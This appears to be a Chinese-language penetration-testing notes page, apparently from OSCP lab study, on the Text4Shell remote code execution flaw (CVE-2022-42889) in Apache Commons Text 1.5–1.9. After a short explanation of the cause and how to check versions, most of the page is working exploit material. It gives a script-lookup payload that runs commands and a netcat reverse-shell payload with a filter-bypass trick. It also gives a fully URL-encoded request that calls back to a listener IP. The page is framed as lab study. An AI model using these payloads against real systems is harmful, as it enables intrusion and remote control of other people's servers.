# 💥 Apache Commons Text 遠端代碼執行 (text4shell)

本文件說明 Apache Commons Text 遠端代碼執行漏洞 (CVE-2022-42889 / Text4Shell) 的漏洞成因、檢測方法與利用技巧。

---

## 🔍 漏洞成因與原理

**Apache Commons Text** 是一個開源的 Java 庫，用於處理文本和字元串。在其 `1.5` 到 `1.9` 版本中，提供了一個稱為 **StringSubstitutor** 的插值器類（String Lookup），它支援多種數據來源的插值解析。

漏洞的主要成因是 Apache Commons Text 預設啟用了 `script`、`dns` 和 `url` 等高風險的 Lookup 協定。當應用程式將不受信任的用戶輸入直接傳遞給 `StringSubstitutor` 的解析方法時，攻擊者可以構造包含特殊協議首碼的插值 Payload。

例如使用 `script` 協定：`${script:javascript:...}`，它會使用 JVM 內建的 JavaScript 引擎（如 Nashorn）來解析並執行任意 JavaScript 腳本，從而導致**遠端代碼執行 (RCE)**。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
若在目標目錄或變更日誌（如 `/CHANGELOG`）中發現 Apache Commons Text 版本為 `1.5 ~ 1.9` 之間，則極可能存在此弱點。

### 2. 基本利用方法 (RCE)
當網頁端存在可控的參數被傳遞至 `StringSubstitutor`（例如 `?query=`），可直接構造 Payload。

*   **基礎測試 (創建檔案)**：
    ```javascript
    ${script:javascript:java.lang.Runtime.getRuntime().exec('touch /tmp/p0wned')}
    ```

*   **Bash 反彈 Shell (需要對特殊字元與管道進行繞過與編碼)**：
    由於字串長度限制或特殊字元過濾，直接執行反彈 Shell 容易被截斷或失敗。
    
    可以使用下方的 `bash -c $@` 繞過語法：
    ```javascript
    ${script:javascript:java.lang.Runtime.getRuntime().exec('bash -c $@|bash 0 echo rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <ATTACKER_IP> <PORT> >/tmp/f')}
    ```
    
    > [!NOTE]
    > **繞過原理說明**：
    > - 利用 `bash 0 echo <CMD>` 格式，將真正要執行的複雜命令作為參數傳入。
    > - `bash -c $@` 會調用剩餘的參數列表並合併執行，這能成功避免直接寫入特殊重導向符號（如 `>` 或 `&`）時造成的 Java 剖析錯誤。

*   **URL 編碼**：
    送出 Request 時，必須將整個 Payload 進行完整的 URL 編碼：
    ```url
    /search?query=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27bash%20-c%20%24%40%7Cbash%200%20echo%20rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7Csh%20-i%202%3E%261%7Cnc%20192.168.45.168%204444%20%3E%2Ftmp%2Ff%27%29%7D
    ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-B]]（在 192.168.x.150 Linux 獨立主機上，從 `/CHANGELOG` 中發現使用了 Apache Commons Text 1.8。在 `/search?query=` 端點傳入經過 URL 編碼的 JavaScript 執行 Payload，藉由 `bash -c $@|bash 0 echo ...` 繞過字元限制，成功連回 reverse shell 取得 `dev` 權限）。

---

## 🔗 資料來源 (References)
* [CVE-2022-42889-PoC (GitHub)](https://github.com/sunnyvale-it/CVE-2022-42889-PoC)
